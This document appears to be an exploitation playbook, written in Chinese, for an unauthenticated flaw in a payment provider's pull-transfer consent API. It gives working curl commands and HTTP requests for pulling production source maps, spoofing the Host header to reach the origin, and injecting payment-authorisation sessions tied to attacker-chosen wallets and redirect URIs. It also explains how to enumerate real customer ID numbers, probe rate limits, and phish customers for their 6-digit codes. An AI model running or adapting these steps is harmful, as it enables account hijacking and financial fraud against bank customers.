# consent /v1/public/pull-transfer-consent 未授权注入拉款授权会话（公网直服边缘）

> 同一后端、同一缺陷的两种到达方式：
> - **公网直服（本条主证据，finding#944）**：`consent-east.<TARGET>` 直接解析并服务 API，无需任何 Host 头。
> - **隐藏边缘（finding#793）**：`consent.<TARGET>` 在 Front Door 上 404，需源站主机名 + `Host: consent.<TARGET>` 直达。

## 0. 前置条件
- 零账号 / 零 Token / 零 Cookie / 无验证码。
- 公网可达 `https://consent-east.<TARGET>`（A 记录直指后端），或拿到 App Gateway 源站主机名（如 `appgweast.<TARGET>`）并可伪造 `Host: consent.<TARGET>`。
- 已知一个真实客户 8 位 DNI（可用 confirmation 端点的 200/500 差分枚举筛出）。
- 本机挂代理/代理池时必须 `curl --noproxy '*'`（Python `trust_env=False`），否则代理页造成假 200 / 假 404。

## 1. 接口契约（来自生产 source map，匿名可下载）
```bash
curl -sk --noproxy '*' https://consent-east.<TARGET>/static/js/main.<hash>.js.map -o main.js.map -w '%{http_code} %{size_download}\n'
# 实测 200，2,245,715 B，sourcesContent 含 466 份源码
# 关键文件：routes/id-input/api.js、routes/code-input/api.js
# 首页 window.SERVER_DATA={"BASE_URL":"https://consent.<TARGET>"}
```
两条接口：
- `POST /v1/public/pull-transfer-consent`
- `POST /v1/public/pull-transfer-consent/confirmation`

## 2. 可达性判定
```bash
# 公网直服边缘：应直接得到业务响应
curl -sk --noproxy '*' -X POST https://consent-east.<TARGET>/v1/public/pull-transfer-consent \
  -H 'Content-Type: application/json' -d '{}' -D -

# 隐藏边缘（对照）：404 + 大 HTML + x-azure-ref → 需走源站
curl -sk --noproxy '*' -X POST https://consent.<TARGET>/v1/public/pull-transfer-consent -D - -o /dev/null

# 源站 + Host 伪造
curl -sk --noproxy '*' -X POST https://appgweast.<TARGET>/v1/public/pull-transfer-consent \
  -H 'Host: consent.<TARGET>' -H 'Content-Type: application/json' -d '{}' -D -
# 判据：业务 JSON / 4xx 且头含 x-source: bb
```

## 3. 注入拉款授权 / 账户绑定会话
```http
POST /v1/public/pull-transfer-consent HTTP/2
Host: consent-east.<TARGET>
Content-Type: application/json

{"dni":"<REAL_DNI>","identifier":"<ATTACKER_UUID>","wallet_id":"<ATTACKER_UUID>","state":"stE"}
```
```text
HTTP/2 201
content-length: 0
x-source: bb
access-control-allow-origin: https://consent-east.<TARGET>
```
`identifier` / `wallet_id` / `state` 完全由攻击者指定，服务端不做归属或白名单校验。

## 4. 证明会话确实存在（关键正控）
```http
POST /v1/public/pull-transfer-consent/confirmation HTTP/2
Host: consent-east.<TARGET>
Content-Type: application/json

{"dni":"<REAL_DNI>","token":"111111","identifier":"<同一UUID>","redirect_uri":"https://example.com/cb","state":"stE","wallet_id":"<同一UUID>"}
```
```text
HTTP/2 401
{"code":"unauthorized","message":"Unauthorized"}
```
- 401 ⇒ 该 identifier 下存在刚创建的待确认会话（第 3 步写入生效）。
- 200 `error=server_error` 或 500 ⇒ 会话不存在（注入失败或 identifier 不一致）。

## 5. 对照实验（排除假阳性）
换一个全新随机 identifier，不调用 consent 直接打 confirmation：
```text
HTTP/2 200
{"redirect":"https://example.com/cb2?state=stF&error=server_error&error_description=Error del servidor o servicio no disponible"}
```
⇒ 无会话时是 `server_error`，因此第 4 步的 401 只能来自我方注入的会话。
同时可见 `redirect_uri`、`state` 被原样反射。

## 6. 尝试上限与会话终结
同一会话继续错码（第 3 次）：
```text
HTTP/2 200
{"redirect":"https://example.com/cb?state=stE&error=access_denied&error_description=Acceso denegado por el servidor de autenticación"}
```
⇒ 认证服务器终结会话；攻击者的 redirect/state 仍原样反射，授权结果可投递到任意 URL。

## 7. CCT 贷款分期代扣支路（已证否，别再试）
同一端点追加 CCT 入参：
```json
{"dni":"<REAL_DNI>","identifier":"<UUID>","wallet_id":"<UUID>","state":"s1",
 "scope":"cct","loan_id":"L1","loan_creditor_name":"X","loan_creditor_cuit":"<11位CUIT>",
 "loan_installment_amount_in_cents":100000,"loan_currency":"ARS","loan_total_installments":12,
 "loan_end_date":"2027-01-01","loan_periodicity_in_days":30,"loan_payment_type":["a"]}
```
```text
HTTP/2 403
{"code":"cct_disabled","message":"Cobro con Transferencia is not available"}
```
⇒ 服务端开关关闭，两条边缘一致，该支路不可利用。

## 判据速查
| 现象 | 含义 |
|---|---|
| 404 + 大 HTML + x-azure-ref | 该边缘被 Front Door 挡住，换源站主机名 + Host 伪造 |
| 201 + content-length: 0 + x-source: bb | 会话注入成功 |
| 401 {"code":"unauthorized"} | 会话存在（正控） |
| 200 {"redirect":...error=server_error} | 会话不存在（负控） |
| 200 {"redirect":...error=access_denied} | 错误码次数用尽，会话终结，redirect_uri/state 反射 |
| 403 {"code":"cct_disabled"} | CCT 代扣支路关闭 |
| 429 {} | 该 DNI 限速（约第 7 次起，≥5 分钟不恢复） |

## 8. 字段校验与限速实测
- `dni` 传 `"abc"`、`"1' OR '1'='1"`、`"<script>x</script>"` 均 201；`identifier` / `wallet_id` / `redirect_uri` 任意字符串均被接受 → 201 不能作为 DNI 有效的证据。
- 同 DNI 连续 consent：前 6 次 201，第 7 次起 429 `{}`，≥5 分钟不恢复（按 DNI 限速，非 WAF）。
- 单会话错误 token 仅容 2 次，第 3 次终结。

## 9. 影响
社工/钓鱼路径成立：诱导真实客户在自己 App 中取出 6 位码并回报，即可按攻击者指定的 `wallet_id` 与 `redirect_uri` 完成对该客户账户的「账户绑定/拉款授权」，授权结果与授权码投递到攻击者 URL。纯撞码不可行。